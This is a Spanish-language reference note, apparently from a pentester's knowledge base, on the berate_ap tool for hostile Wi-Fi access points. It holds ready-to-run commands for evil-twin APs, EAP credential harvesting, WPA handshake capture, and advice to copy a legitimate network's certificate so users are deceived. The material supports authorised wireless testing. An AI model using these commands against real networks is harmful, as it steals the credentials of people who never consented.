---
tags:
  - Wi-Fi/Evil-Twin
  - Tipo/Introduccion
Descripción: "El AP hostil en una línea de comando: flags de MANA y WPE, las dos incompatibilidades que no dan error, y por qué es lo que se pone en un informe"
Fecha de actualización: 2026-12-16
Nota previa: 
Nota siguiente: 
Area: "[[berate_ap.base|berate_ap]]"
---

<mark style="background: #ADCCFFA6;">`berate_ap` no es un framework: es `create_ap` modificado para levantar redes EAP y `hostapd-mana` desde una sola línea</mark>. No tiene menú, y eso en campo es la ventaja: se guioniza, se versiona, se reproduce y cabe entero en una línea del informe.

| | |
| - | - |
| Repositorio | [`sensepost/berate_ap`](https://github.com/sensepost/berate_ap) |
| Último *push* | 2026-08-27 |
| Estrellas | 251 |
| Releases | **Ninguna**: se usa desde `master` |
| Base | `create_ap` + `hostapd-mana` |

# Requisito previo

*"This script requires hostapd-mana to be in the path."*

```shell-session
$ git clone --branch 2.12 --depth 1 https://github.com/sensepost/hostapd-mana
$ cd hostapd-mana/hostapd && make -j$(nproc)
$ export PATH="$PATH:$(pwd)"
```

> [!danger]+ Clonar `master` de `hostapd-mana` da la 2.10
> `master/src/common/version.h` declara `VERSION_STR "2.10"`; sólo la etiqueta `2.12` declara `"2.12"`. <mark style="background: #FF5582A6;">Sin `--branch 2.12` no se tienen `sae_pwe`, los *overrides* de RSN ni los parches de SAE de agosto de 2026</mark> → [[07 - Karma y MANA]].

# Los comandos que importan

```shell-session
# Enterprise con MANA, con el fichero de usuarios EAP por defecto
$ sudo berate_ap --eap --mana wlan0 eth0 MiAccessPoint

# Cosecha de retos y respuestas EAP al estilo hostapd-wpe
$ sudo berate_ap --eap --mana-wpe wlan0 eth0 MiAccessPoint

# Modo ruidoso: mostrar a los clientes TODOS los AP vistos por MANA
$ sudo berate_ap --eap --mana --mana-loud wlan0 eth0 MiAccessPoint

# Captura de handshakes WPA, sin salida a Internet, contraseña irrelevante
$ sudo berate_ap --mana-wpa -n wlan0 CorpWiFi "ANYPASSWORD"

# Puentear contra la interfaz de salida en vez de hacer NAT
$ sudo berate_ap --eap --mana -m bridge wlan0 eth0 MiAccessPoint

# Reenviar a un RADIUS real en vez de usar el integrado
$ sudo berate_ap --eap --radius-server 192.168.1.1:1812 --radius-secret=P@ssw0rd wlan0 eth0 MiAP
```

| Flag | Efecto |
| ---- | ------ |
| `--eap` | AP 802.1X con RADIUS integrado y generación de certificado |
| `--mana` | Motor MANA → [[03 - Karma, MANA y las respuestas dirigidas]] |
| `--mana-loud` | *"show devices every access point seen by Mana"* |
| `--mana-wpe` | Ataques WPE |
| `--mana-eapsuccess`, `--mana-eaptls` | Variantes del WPE |
| `--mana-credout <f>` | Credenciales; por defecto `/tmp/hostapd.credout` |
| `--mana-wpa` | Captura de handshakes |
| `--mana-wpaout <f>` | `hccapx`; por defecto `/tmp/hostapd.hccapx` |
| `-n` | **Sin** salida a Internet |
| `-m bridge` | Puentea en vez de NAT |
| `--eap-user-file`, `--eap-cert-path` | Usuarios y certificados propios |
| `--radius-server`, `--radius-secret` | RADIUS externo |

# Las dos incompatibilidades que no dan error

> [!warning]+ Fallos silenciosos documentados en el propio README
> 1. *"Mana WPE attacks are no longer done by default when using `--mana` and have to be enabled seperatly"* → **`--mana-wpe` no se activa con `--mana`**.
> 2. *"[`--mana-wpa`] currently requires that mana attacks be disabled"* → **`--mana --mana-wpa` juntos no capturan nada**.
>
> <mark style="background: #FF5582A6;">Ninguna de las dos produce un mensaje de error</mark>: el AP se levanta, los clientes se asocian y el fichero de salida queda vacío. Es el fallo que más tiempo hace perder con esta herramienta.

# El certificado: lo que decide el ataque

Al levantar un AP EAP, `berate_ap` **pregunta interactivamente** los campos del certificado. Su README es explícito sobre qué hay que poner:

> *"it is in your interest to make your certificate look as similar to the legitimate APs as possible... try input sensible values"*

<mark style="background: #8000E1A6;">Eso implica haber capturado antes el certificado real</mark> y copiar su sujeto, su emisor y su nombre común. El reconocimiento previo está en [[07 - Reconocimiento de una red WPA2-Enterprise]], y el certificado ya extraído y guardado campo a campo lo da `wifi_db` en su vista `CertificateAP` → [[00 - wifi_db]].

Un certificado con `CN=hostapd` o con valores por defecto es lo que hace que un usuario atento cancele la conexión, y lo que queda registrado en el log del suplicante como intento de suplantación → [[10 - Detección y evasión del evil twin]].

# `extract_EAP.sh`

Trae un script aparte que saca identidades y retos de una captura o de una interfaz en vivo:

```shell-session
$ ./extract_EAP.sh -r captura.pcap
$ ./extract_EAP.sh -i wlan0
```

Útil para procesar material capturado con otra herramienta sin montar nada más.

# Por qué un operador senior lo prefiere

| `airgeddon` / `fluxion` | `berate_ap` |
| ----------------------- | ----------- |
| Menú interactivo | **Una línea** |
| No se guioniza | Se mete en un script y se versiona |
| El informe lleva capturas de pantalla | El informe lleva el comando exacto |
| Cubre más técnicas | Sólo AP hostil, pero bien |
| Resuelve las dependencias por ti | También: trae `hostapd-mana` resuelto |

<mark style="background: #FFB8EBA6;">La tercera fila es el argumento de fondo</mark>: un comando documenta el ataque de forma verificable y repetible por el cliente, y una secuencia de pantallazos de un menú no. Para la pila montada enteramente a mano, con el control total, está [[05 - La infraestructura del AP hostil]].

> [!info]+ Fuentes de esta nota
> Todos los comandos de ejemplo, los flags, las dos incompatibilidades, los valores por defecto de `--mana-credout` y `--mana-wpaout`, el requisito de tener `hostapd-mana` en el `PATH` y el consejo sobre el certificado, del [README de `sensepost/berate_ap`](https://github.com/sensepost/berate_ap), consultado el 2026-12-16. La discrepancia de `VERSION_STR` entre `master` y la etiqueta `2.12` de `hostapd-mana` se verificó leyendo `src/common/version.h` en ambas referencias. Último *push* y estrellas, de la API de GitHub.
